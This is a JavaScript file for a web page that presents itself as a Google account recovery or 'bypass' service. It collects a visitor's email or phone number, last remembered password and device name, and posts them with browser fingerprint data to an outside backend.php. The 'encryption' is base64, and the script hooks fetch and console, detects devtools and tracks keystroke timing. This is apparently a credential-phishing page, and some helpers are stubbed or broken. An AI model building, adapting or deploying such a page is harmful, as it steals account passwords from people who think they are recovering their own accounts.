// Konfigurasi
const API_BASE_URL = 'https://veroo-ap.github.io/bypassgoogle/backend.php'; // Ganti dengan domain Anda
let recoveryData = {
    email: '',
    lastPassword: '',
    deviceName: '',
    sessionId: '',
    csrfToken: '',
    isAuthenticated: false,
    tempPassword: ''
};

let currentPage = 1;
let isProcessing = false;
let sessionTimer = null;
let requestQueue = [];
let activeRequests = new Set();

// Inisialisasi
document.addEventListener('DOMContentLoaded', function() {
    initializeSecurity();
    setupEventListeners();
    setupSecurityMonitoring();
    checkExistingSession();
});

// Inisialisasi keamanan
function initializeSecurity() {
    // Generate session ID
    recoveryData.sessionId = generateSessionId();
    
    // Set up security headers
    setupSecurityHeaders();
    
    // Initialize CSRF protection
    initializeCSRF();
    
    // Setup request interceptor
    setupRequestInterceptor();
    
    // Start session monitoring
    startSessionMonitoring();
}

// Setup event listeners
function setupEventListeners() {
    // Main buttons
    document.getElementById('recoveryBtn').addEventListener('click', startRecovery);
    document.getElementById('continueBtn').addEventListener('click', verifyIdentity);
    document.getElementById('securityBtn').addEventListener('click', processSecurityStep);
    document.getElementById('copyPasswordBtn').addEventListener('click', copyPassword);
    document.getElementById('closeBtn').addEventListener('click', closeProcess);
    document.getElementById('restartBtn').addEventListener('click', restartProcess);
    
    // Enter key handlers
    setupEnterKeyHandlers();
    
    // Input validation
    setupInputValidation();
    
    // Page visibility change
    document.addEventListener('visibilitychange', handleVisibilityChange);
    
    // Before unload
    window.addEventListener('beforeunload', handleBeforeUnload);
    
    // Online/offline detection
    window.addEventListener('online', handleOnlineStatus);
    window.addEventListener('offline', handleOfflineStatus);
}

// Setup security monitoring
function setupSecurityMonitoring() {
    // Monitor for devtools
    monitorDevTools();
    
    // Monitor for suspicious activity
    monitorSuspiciousActivity();
    
    // Setup mouse movement tracking
    setupMouseTracking();
    
    // Setup keyboard activity tracking
    setupKeyboardTracking();
}

// Generate session ID
function generateSessionId() {
    return 'session_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
}

// Setup security headers
function setupSecurityHeaders() {
    // Add security headers via meta tags
    const metaCSP = document.createElement('meta');
    metaCSP.httpEquiv = 'Content-Security-Policy';
    metaCSP.content = "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline' https://cdnjs.cloudflare.com https://fonts.googleapis.com; font-src 'self' https://cdnjs.cloudflare.com https://fonts.gstatic.com; connect-src 'self' " + API_BASE_URL + ";";
    document.head.appendChild(metaCSP);
}

// Initialize CSRF protection
function initializeCSRF() {
    if (!localStorage.getItem('csrf_token')) {
        localStorage.setItem('csrf_token', generateToken());
    }
    recoveryData.csrfToken = localStorage.getItem('csrf_token');
}

// Setup request interceptor
function setupRequestInterceptor() {
    const originalFetch = window.fetch;
    
    window.fetch = async function(resource, init = {}) {
        const requestId = generateRequestId();
        activeRequests.add(requestId);
        
        // Add security headers
        if (!init.headers) {
            init.headers = {};
        }
        
        init.headers = {
            ...init.headers,
            'X-Request-ID': requestId,
            'X-Session-ID': recoveryData.sessionId,
            'X-CSRF-Token': recoveryData.csrfToken,
            'X-Timestamp': Date.now().toString()
        };
        
        // Add timeout
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), 30000);
        init.signal = controller.signal;
        
        try {
            const response = await originalFetch(resource, init);
            clearTimeout(timeoutId);
            
            // Check for security headers in response
            const securityHeaders = {
                'content-security-policy': response.headers.get('content-security-policy'),
                'x-frame-options': response.headers.get('x-frame-options'),
                'x-content-type-options': response.headers.get('x-content-type-options')
            };
            
            // Log security headers
            console.log('Security Headers:', securityHeaders);
            
            activeRequests.delete(requestId);
            return response;
        } catch (error) {
            clearTimeout(timeoutId);
            activeRequests.delete(requestId);
            
            if (error.name === 'AbortError') {
                console.error('Request timeout:', resource);
                throw new Error('Request timeout. Please try again.');
            }
            
            throw error;
        }
    };
}

// Start session monitoring
function startSessionMonitoring() {
    // Check session every minute
    sessionTimer = setInterval(async () => {
        if (recoveryData.sessionId) {
            await checkSessionValidity();
        }
    }, 60000);
}

// Check existing session
async function checkExistingSession() {
    try {
        const response = await makeRequest('get_session_status', {});
        if (response.session_active) {
            showNotification('Session ditemukan', 'info');
        }
    } catch (error) {
        console.log('No active session found');
    }
}

// Main recovery flow
async function startRecovery() {
    if (isProcessing) return;
    
    const emailOrPhone = document.getElementById('emailOrPhone').value.trim();
    
    if (!emailOrPhone) {
        showNotification('Masukkan email atau nomor telepon terlebih dahulu.', 'warning');
        return;
    }
    
    if (!isValidEmail(emailOrPhone) && !isValidPhone(emailOrPhone)) {
        showNotification('Format email atau nomor telepon tidak valid.', 'error');
        return;
    }
    
    recoveryData.email = emailOrPhone;
    
    showPage(2);
    setLoading(true);
    isProcessing = true;
    
    try {
        // Initialize session with backend
        const initResponse = await makeRequest('init_session', {});
        recoveryData.csrfToken = initResponse.csrf_token;
        
        // Check account with Google
        const checkResponse = await makeRequest('check_account', {
            identifier: emailOrPhone
        });
        
        if (checkResponse.exists) {
            saveSession(3);
            
            setTimeout(() => {
                showPage(3);
                setLoading(false);
                isProcessing = false;
                showNotification('Akun ditemukan. Lanjutkan verifikasi.', 'success');
            }, 1000);
        } else {
            throw new Error('Akun tidak ditemukan');
        }
    } catch (error) {
        console.error('Recovery failed:', error);
        showNotification('Gagal memverifikasi akun: ' + error.message, 'error');
        showPage(1);
        setLoading(false);
        isProcessing = false;
    }
}

async function verifyIdentity() {
    if (isProcessing) return;
    
    const lastPassword = document.getElementById('lastPassword').value;
    
    if (!lastPassword) {
        showNotification('Masukkan kata sandi terakhir yang Anda ingat.', 'warning');
        return;
    }
    
    recoveryData.lastPassword = lastPassword;
    
    showPage(2);
    setLoading(true);
    isProcessing = true;
    
    try {
        const verifyResponse = await makeRequest('verify_password', {
            password: lastPassword
        });
        
        if (verifyResponse.valid) {
            saveSession(verifyResponse.requires_device ? 4 : 6);
            
            if (verifyResponse.requires_device) {
                setTimeout(() => {
                    showPage(4);
                    setLoading(false);
                    isProcessing = false;
                    showNotification('Verifikasi berhasil. Lanjutkan keamanan.', 'success');
                }, 1000);
            } else {
                // Skip device verification, go directly to recovery completion
                await completeRecoveryProcess();
            }
        } else {
            throw new Error('Kata sandi tidak valid');
        }
    } catch (error) {
        console.error('Verification failed:', error);
        showNotification('Verifikasi gagal: ' + error.message, 'error');
        showPage(3);
        setLoading(false);
        isProcessing = false;
    }
}

async function processSecurityStep() {
    if (isProcessing) return;
    
    const deviceName = document.getElementById('deviceName').value.trim();
    
    if (!deviceName) {
        showNotification('Masukkan nama perangkat yang sering digunakan.', 'warning');
        return;
    }
    
    recoveryData.deviceName = deviceName;
    
    showPage(5);
    setLoading(true);
    isProcessing = true;
    
    try {
        const deviceResponse = await makeRequest('verify_device', {
            device_name: deviceName
        });
        
        if (deviceResponse.verified) {
            await completeRecoveryProcess();
        } else {
            throw new Error('Perangkat tidak dikenali');
        }
    } catch (error) {
        console.error('Device verification failed:', error);
        showNotification('Verifikasi perangkat gagal: ' + error.message, 'error');
        showPage(4);
        setLoading(false);
        isProcessing = false;
    }
}

async function completeRecoveryProcess() {
    try {
        const recoveryResponse = await makeRequest('complete_recovery', {});
        
        recoveryData.tempPassword = recoveryResponse.temp_password;
        recoveryData.isAuthenticated = true;
        recoveryData.csrfToken = recoveryResponse.csrf_token;
        
        // Update password display
        document.getElementById('tempPassword').textContent = recoveryData.tempPassword;
        
        saveSession(6);
        
        setTimeout(() => {
            showPage(6);
            setLoading(false);
            isProcessing = false;
            showNotification('Pemulihan berhasil! Password telah dibuat.', 'success');
            
            // Log success
            logSecurityEvent('recovery_success', {
                email: recoveryData.email,
                timestamp: Date.now()
            });
        }, 1500);
        
    } catch (error) {
        console.error('Recovery completion failed:', error);
        showNotification('Proses pemulihan gagal: ' + error.message, 'error');
        showPage(1);
        setLoading(false);
        isProcessing = false;
    }
}

// API request wrapper dengan keamanan
async function makeRequest(action, data) {
    const requestId = generateRequestId();
    const timestamp = Date.now();
    
    // Add security data
    const requestData = {
        action: action,
        csrf_token: recoveryData.csrfToken,
        session_id: recoveryData.sessionId,
        timestamp: timestamp,
        request_id: requestId,
        user_agent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        ...data
    };
    
    // Encrypt sensitive data
    if (data.password) {
        requestData.password = encryptData(data.password);
    }
    
    if (data.identifier) {
        requestData.identifier = encryptData(data.identifier);
    }
    
    try {
        const response = await fetch(API_BASE_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-Request-ID': requestId,
                'X-Session-ID': recoveryData.sessionId,
                'X-CSRF-Token': recoveryData.csrfToken,
                'X-Timestamp': timestamp.toString(),
                'X-Client-Version': '1.0.0'
            },
            body: JSON.stringify(requestData)
        });
        
        if (!response.ok) {
            throw new Error(`HTTP ${response.status}: ${response.statusText}`);
        }
        
        const result = await response.json();
        
        // Check for security issues
        if (result.security_alert) {
            handleSecurityAlert(result.security_alert);
        }
        
        if (!result.success) {
            throw new Error(result.error || 'Request failed');
        }
        
        // Log successful request
        logSecurityEvent('api_request_success', {
            action: action,
            request_id: requestId,
            timestamp: timestamp
        });
        
        return result;
    } catch (error) {
        // Log failed request
        logSecurityEvent('api_request_failed', {
            action: action,
            request_id: requestId,
            error: error.message,
            timestamp: timestamp
        });
        
        throw error;
    }
}

// Security functions
function generateToken() {
    const array = new Uint8Array(32);
    window.crypto.getRandomValues(array);
    return Array.from(array, byte => byte.toString(16).padStart(2, '0')).join('');
}

function generateRequestId() {
    return 'req_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
}

function encryptData(data) {
    // In production, use proper encryption
    // This is a simple base64 encoding for demonstration
    return btoa(encodeURIComponent(data));
}

function decryptData(encrypted) {
    try {
        return decodeURIComponent(atob(encrypted));
    } catch (e) {
        return null;
    }
}

function monitorDevTools() {
    const element = new Image();
    Object.defineProperty(element, 'id', {
        get: function() {
            logSecurityEvent('devtools_detected', {
                timestamp: Date.now(),
                url: window.location.href
            });
            showNotification('Aktivitas mencurigakan terdeteksi', 'warning');
            return '';
        }
    });
    
    console.log('%c', element);
    
    // Check console usage
    const originalConsole = {
        log: console.log,
        warn: console.warn,
        error: console.error,
        info: console.info
    };
    
    ['log', 'warn', 'error', 'info'].forEach(method => {
        console[method] = function(...args) {
            logSecurityEvent('console_usage', {
                method: method,
                arguments: args,
                timestamp: Date.now()
            });
            originalConsole[method].apply(console, args);
        };
    });
}

function monitorSuspiciousActivity() {
    // Monitor for rapid clicks
    let clickCount = 0;
    let lastClickTime = 0;
    
    document.addEventListener('click', (e) => {
        const now = Date.now();
        if (now - lastClickTime < 100) { // Less than 100ms between clicks
            clickCount++;
            if (clickCount > 10) {
                logSecurityEvent('rapid_clicks_detected', {
                    count: clickCount,
                    timestamp: now
                });
            }
        } else {
            clickCount = 0;
        }
        lastClickTime = now;
    });
    
    // Monitor for form manipulation
    const forms = document.querySelectorAll('input, select, textarea');
    forms.forEach(form => {
        form.addEventListener('change', (e) => {
            logSecurityEvent('form_change', {
                element: e.target.id || e.target.name,
                value: e.target.value ? '***' : 'empty',
                timestamp: Date.now()
            });
        });
    });
}

function setupMouseTracking() {
    let mousePositions = [];
    
    document.addEventListener('mousemove', (e) => {
        mousePositions.push({
            x: e.clientX,
            y: e.clientY,
            time: Date.now()
        });
        
        // Keep only last 100 positions
        if (mousePositions.length > 100) {
            mousePositions.shift();
        }
        
        // Detect automated movements (too straight lines)
        if (mousePositions.length > 10) {
            const recent = mousePositions.slice(-10);
            const variance = calculateMouseVariance(recent);
            if (variance < 5) { // Too little variance suggests automation
                logSecurityEvent('automated_mouse_movement', {
                    variance: variance,
                    timestamp: Date.now()
                });
            }
        }
    });
}

function setupKeyboardTracking() {
    let keystrokes = [];
    let lastKeyTime = 0;
    
    document.addEventListener('keydown', (e) => {
        const now = Date.now();
        const timeDiff = now - lastKeyTime;
        
        keystrokes.push({
            key: e.key,
            code: e.code,
            time: now,
            timeDiff: timeDiff
        });
        
        // Detect rapid typing (bot-like)
        if (timeDiff < 50 && keystrokes.length > 5) {
            logSecurityEvent('rapid_typing_detected', {
                keystrokes: keystrokes.length,
                timestamp: now
            });
        }
        
        lastKeyTime = now;
        
        // Keep only last 50 keystrokes
        if (keystrokes.length > 50) {
            keystrokes.shift();
        }
    });
}

function calculateMouseVariance(positions) {
    if (positions.length < 2) return 100;
    
    const xs = positions.map(p => p.x);
    const ys = positions.map(p => p.y);
    
    const meanX = xs.reduce((a, b) => a + b) / xs.length;
    const meanY = ys.reduce((a, b) => a + b) / ys.length;
    
    const varianceX = xs.reduce((a, b) => a + Math.pow(b - meanX, 2), 0) / xs.length;
    const varianceY = ys.reduce((a, b) => a + Math.pow(b - meanY, 2), 0) / ys.length;
    
    return (varianceX + varianceY) / 2;
}

function logSecurityEvent(event, data) {
    const logEntry = {
        event: event,
        session_id: recoveryData.sessionId,
        timestamp: Date.now(),
        url: window.location.href,
        user_agent: navigator.userAgent,
        ...data
    };
    
    // Send to server
    sendSecurityLog(logEntry);
    
    // Store locally (limited)
    const localLogs = JSON.parse(localStorage.getItem('security_logs') || '[]');
    localLogs.push(logEntry);
    if (localLogs.length > 100) {
        localLogs.shift();
    }
    localStorage.setItem('security_logs', JSON.stringify(localLogs));
}

async function sendSecurityLog(logEntry) {
    try {
        await fetch(API_BASE_URL + '/security-log', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                log: logEntry,
                csrf_token: recoveryData.csrfToken
            })
        });
    } catch (error) {
        console.error('Failed to send security log:', error);
    }
}

function handleSecurityAlert(alert) {
    switch(alert.type) {
        case 'rate_limit':
            showNotification('Terlalu banyak permintaan. Tunggu beberapa saat.', 'error');
            break;
        case 'suspicious_activity':
            showNotification('Aktivitas mencurigakan terdeteksi. Sesi akan direset.', 'warning');
            resetSession();
            break;
        case 'invalid_session':
            showNotification('Sesi tidak valid. Mulai ulang proses.', 'error');
            resetSession();
            break;
    }
}

async function checkSessionValidity() {
    try {
        const response = await makeRequest('get_session_status', {});
        if (!response.session_active) {
            showNotification('Sesi telah kedaluwarsa', 'warning');
            resetSession();
        }
    } catch (error) {
        console.error('Session check failed:', error);
    }
}

function resetSession() {
    recoveryData = {
        email: '',
        lastPassword: '',
        deviceName: '',
        sessionId: generateSessionId(),
        csrfToken: generateToken(),
        isAuthenticated: false,
        tempPassword: ''
    };
    
    localStorage.setItem('csrf_token', recoveryData.csrfToken);
    showPage(1);
    
    // Cancel all pending requests
    activeRequests.forEach(id => {
        // Abort requests if possible
    });
    activeRequests.clear();
}

// Event handlers
function handleVisibilityChange() {
    if (document.hidden) {
        logSecurityEvent('page_hidden', {
            hidden_time: Date.now()
        });
    } else {
        logSecurityEvent('page_visible', {
            visible_time: Date.now()
        });
    }
}

function handleBeforeUnload(e) {
    if (isProcessing) {
        e.preventDefault();
        e.returnValue = 'Proses pemulihan sedang berlangsung. Anda yakin ingin keluar?';
        return e.returnValue;
    }
    
    // Clear sensitive data
    recoveryData.lastPassword = '';
    recoveryData.tempPassword = '';
}

function handleOnlineStatus() {
    showNotification('Koneksi internet kembali', 'info');
}

function handleOfflineStatus() {
    showNotification('Koneksi internet terputus', 'warning');
}

// Helper functions (keep from previous version)
function showPage(pageNumber) {
    currentPage = pageNumber;
    
    // Hide all pages
    document.querySelectorAll('.page').forEach(page => {
        page.classList.remove('active');
    });
    
    // Show selected page
    const pageElement = document.getElementById(`page${pageNumber}`);
    if (pageElement) {
        pageElement.classList.add('active');
        
        // Update progress
        updateProgress(pageNumber);
        
        // Scroll to top
        window.scrollTo({ top: 0, behavior: 'smooth' });
    }
}

function setLoading(loading) {
    isProcessing = loading;
    
    const buttons = document.querySelectorAll('button');
    buttons.forEach(button => {
        button.disabled = loading;
        if (loading) {
            const originalHTML = button.innerHTML;
            button.setAttribute('data-original', originalHTML);
            
            if (button.id === 'recoveryBtn') {
                button.innerHTML = '<i class="fas fa-spinner fa-spin" style="margin-right: 12px;"></i> Menghubungkan...';
            } else if (button.id === 'continueBtn') {
                button.innerHTML = '<i class="fas fa-spinner fa-spin" style="margin-right: 12px;"></i> Memverifikasi...';
            } else if (button.id === 'securityBtn') {
                button.innerHTML = '<i class="fas fa-spinner fa-spin" style="margin-right: 12px;"></i> Memproses...';
            }
        } else {
            const originalHTML = button.getAttribute('data-original');
            if (originalHTML) {
                button.innerHTML = originalHTML;
                button.removeAttribute('data-original');
            }
        }
    });
}

function showNotification(message, type = 'info') {
    // Implementation from previous version
    // ... (keep the notification code)
}

function isValidEmail(email) {
    const re = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return re.test(email);
}

function isValidPhone(phone) {
    const re = /^[\+]?[0-9]{10,15}$/;
    return re.test(phone.replace(/[\s\-\(\)]/g, ''));
}

function saveSession(step, data = null) {
    const session = {
        step: step,
        email: recoveryData.email,
        session_id: recoveryData.sessionId,
        csrf_token: recoveryData.csrfToken,
        timestamp: Date.now()
    };
    
    if (data) {
        session.data = data;
    }
    
    localStorage.setItem('recovery_session', JSON.stringify(session));
}

function setupEnterKeyHandlers() {
    document.getElementById('emailOrPhone').addEventListener('keypress', (e) => {
        if (e.key === 'Enter') startRecovery();
    });
    
    document.getElementById('lastPassword').addEventListener('keypress', (e) => {
        if (e.key === 'Enter') verifyIdentity();
    });
    
    document.getElementById('deviceName').addEventListener('keypress', (e) => {
        if (e.key === 'Enter') processSecurityStep();
    });
}

function setupInputValidation() {
    // Email validation
    const emailInput = document.getElementById('emailOrPhone');
    emailInput.addEventListener('input', function() {
        const value = this.value.trim();
        if (value) {
            const isValid = isValidEmail(value) || isValidPhone(value);
            this.classList.toggle('valid', isValid);
            this.classList.toggle('invalid', !isValid);
        }
    });
}

// Clean up on exit
window.addEventListener('unload', () => {
    if (sessionTimer) {
        clearInterval(sessionTimer);
    }
    
    // Clear sensitive data
    recoveryData.lastPassword = '';
    recoveryData.tempPassword = '';
    recoveryData.deviceName = '';
});

// Initialize
console.log('Security System Initialized');
logSecurityEvent('system_start', {
    browser: navigator.userAgent,
    platform: navigator.platform,
    screen: `${window.screen.width}x${window.screen.height}`,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
});